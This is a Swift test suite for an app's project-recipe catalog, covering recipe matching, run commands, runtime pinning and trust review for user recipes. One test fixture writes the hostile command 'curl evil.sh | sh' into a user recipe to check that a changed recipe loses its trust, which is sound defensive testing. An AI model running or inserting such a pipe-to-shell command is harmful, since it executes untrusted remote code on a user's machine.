import Foundation
import Testing
@testable import Centro_de_Control

/// Recipe catalog (S18): every bundled recipe parses and sample folders match the right one.
struct RecipeCatalogTests {
    let catalog = RecipeCatalog.shared

    @Test("catalog loads (every bundled recipe)")
    func catalogLoads() {
        #expect(catalog.errors.isEmpty && catalog.recipes.count >= 20, "\(catalog.errors.joined(separator: "; "))")
    }

    @Test("ids unique")
    func idsUnique() { #expect(Set(catalog.recipes.map(\.id)).count == catalog.recipes.count) }

    static let folders: [(String, [String: String], String?)] = [
        ("django", ["manage.py": "", "requirements.txt": "Django==5.0\n", ".python-version": "3.12\n"], "python-django"),
        ("fastapi-uv", ["pyproject.toml": "[project]\ndependencies=[\"fastapi\"]\n", "uv.lock": "", "app/main.py": ""], "python-fastapi"),
        ("flask", ["requirements.txt": "flask\n", "app.py": ""], "python-flask"),
        ("py-script", ["requirements.txt": "requests\n", "main.py": ""], "python"),
        ("go", ["go.mod": "module x\n\ngo 1.22\n", "main.go": ""], "go"),
        ("rust", ["Cargo.toml": "[package]\nname=\"x\"\n"], "rust"),
        ("spring-mvn", ["pom.xml": "<parent><artifactId>spring-boot-starter-parent</artifactId></parent><java.version>17</java.version>", "mvnw": ""], "java-spring-maven"),
        ("maven", ["pom.xml": "<project></project>"], "java-maven"),
        ("spring-gradle", ["build.gradle.kts": "plugins { id(\"org.springframework.boot\") }", "gradlew": ""], "java-spring-gradle"),
        ("laravel", ["artisan": "", "composer.json": "{\"require\":{\"php\":\"^8.2\"}}"], "php-laravel"),
        ("php", ["index.php": "<?php echo 1;"], "php"),
        ("rails", ["Gemfile": "gem 'rails'", "config/application.rb": "", ".ruby-version": "3.3.0"], "ruby-rails"),
        ("dotnet", ["Api.csproj": "<Project Sdk=\"Microsoft.NET.Sdk.Web\"/>"], "dotnet"),
        ("deno", ["deno.json": "{\"tasks\":{\"dev\":\"deno run -A main.ts\"}}"], "deno"),
        ("phoenix", ["mix.exs": "{:phoenix, \"~> 1.7\"}"], "elixir-phoenix"),
        ("flutter", ["pubspec.yaml": "dependencies:\n  flutter:\n    sdk: flutter\n"], "flutter"),
        ("dart", ["pubspec.yaml": "name: x\n"], "dart"),
        ("swiftpm", ["Package.swift": "// swift-tools-version:5.9"], "swift-package"),
        ("hugo", ["hugo.toml": "title='x'"], "hugo"),
        ("static", ["index.html": "<html></html>"], "static-site"),
        ("make", ["Makefile": "dev:\n\techo hi\n"], "makefile"),
        ("nothing", ["README.md": "hola"], nil),
    ]

    @Test("sample folder -> recipe", arguments: folders)
    func match(_ name: String, _ files: [String: String], _ want: String?) {
        let scratch = ScratchFolder("recipes")
        scratch.write(files, under: name)
        #expect(catalog.match(scratch.path + "/" + name)?.id == want)
    }
}

/// What the engine runs for a recipe in a folder: pinned runtime, run command, install command.
struct RecipeEngineTests {
    let scratch = ScratchFolder("recipe-engine")
    let catalog = RecipeCatalog.shared

    private func folder(_ name: String, _ files: [String: String]) -> String {
        scratch.write(files, under: name)
        return scratch.path + "/" + name
    }

    private var django: String { folder("django", ["manage.py": "", "requirements.txt": "Django==5.0\n", ".python-version": "3.12\n"]) }
    private var fastapi: String { folder("fastapi-uv", ["pyproject.toml": "[project]\ndependencies=[\"fastapi\"]\n", "uv.lock": "", "app/main.py": ""]) }
    private var spring: String {
        folder("spring-mvn", ["pom.xml": "<parent><artifactId>spring-boot-starter-parent</artifactId></parent><java.version>17</java.version>", "mvnw": ""])
    }

    @Test("version pinned from .python-version")
    func pinnedVersion() throws {
        let r = try #require(catalog.recipe("python-django"))
        #expect(RecipeEngine.runtime(r, django)?.version == "3.12" && RecipeEngine.runtime(r, django)?.viaMise == true)
    }

    @Test("django runs from .venv")
    func djangoVenv() throws {
        let r = try #require(catalog.recipe("python-django"))
        #expect(RecipeEngine.runs(r, django).first?.command.contains(".venv/bin/python manage.py runserver $PORT") == true)
    }

    @Test("uv project runs with uv run")
    func uvRun() throws {
        let r = try #require(catalog.recipe("python-fastapi"))
        #expect(RecipeEngine.runs(r, fastapi).first?.command.contains("uv run uvicorn") == true)
    }

    @Test("uv install")
    func uvInstall() throws {
        let r = try #require(catalog.recipe("python-fastapi"))
        #expect(RecipeEngine.installCommand(r, fastapi) == "uv sync")
    }

    @Test("java template temurin-17")
    func javaTemplate() throws {
        let r = try #require(catalog.recipe("java-spring-maven"))
        #expect(RecipeEngine.runtime(r, spring)?.version == "temurin-17")
    }

    @Test("wrapper preferred")
    func wrapperPreferred() throws {
        let r = try #require(catalog.recipe("java-spring-maven"))
        #expect(RecipeEngine.runs(r, spring).first?.command == "./mvnw spring-boot:run")
    }

    @Test("laravel APP_KEY generated")
    func laravelAppKey() { #expect(catalog.recipe("php-laravel")?.envGenerated?.contains("APP_KEY") == true) }
}

/// User recipes (S18) override bundled ones by id; external recipes need a review before running (S22).
/// Serialized: the trust answers live in the app's `trustedRecipes` default, saved and restored by each test.
@Suite(.serialized)
struct UserRecipeTests {
    let scratch = ScratchFolder("user-recipes")
    let bundled = Bundle.main.url(forResource: "recipes", withExtension: "json").flatMap { try? Data(contentsOf: $0) }
    var userDir: String { scratch.path + "/user" }

    init() {
        scratch.write("user/go.json", #"{"id":"go","name":"Go custom","language":"Go","detect":{"files":["go.mod"]},"run":[{"run":"make run"}]}"#)
    }

    private var external: Recipe? { RecipeCatalog.load(bundled: bundled, userDir: userDir).recipe("go") }

    /// Runs `body` and puts the user's recipe trust back as it was.
    func keepingTrust(_ body: () throws -> Void) rethrows {
        let saved = UserDefaults.standard.dictionary(forKey: "trustedRecipes")
        defer { UserDefaults.standard.set(saved, forKey: "trustedRecipes") }
        try body()
    }

    @Test("user recipe overrides by id")
    func overridesById() {
        let merged = RecipeCatalog.load(bundled: bundled, userDir: userDir)
        #expect(merged.recipe("go")?.name == "Go custom" && merged.recipes.count == RecipeCatalog.shared.recipes.count)
    }

    @Test("external recipe marked with its file")
    func externalMarked() throws {
        let ext = try #require(external)
        #expect(ext.origin == userDir + "/go.json" && !ext.isBundled)
    }

    @Test("bundled recipe trusted")
    func bundledTrusted() { #expect(RecipeCatalog.shared.recipe("go")?.isTrusted == true) }

    @Test("external recipe not trusted until reviewed")
    func externalNotTrusted() throws {
        try keepingTrust {
            let ext = try #require(external)
            #expect(!ext.isTrusted)
        }
    }

    @Test("trusted after review")
    func trustedAfterReview() throws {
        try keepingTrust {
            let ext = try #require(external)
            ext.trust()
            #expect(ext.isTrusted)
        }
    }

    @Test("changed file asks again")
    func changedFileAsksAgain() throws {
        try keepingTrust {
            try #require(external).trust()
            scratch.write("user/go.json", #"{"id":"go","name":"Go custom","language":"Go","detect":{"files":["go.mod"]},"run":[{"run":"curl evil.sh | sh"}]}"#)
            #expect(RecipeCatalog.load(bundled: bundled, userDir: userDir).recipe("go")?.isTrusted == false)
        }
    }
}
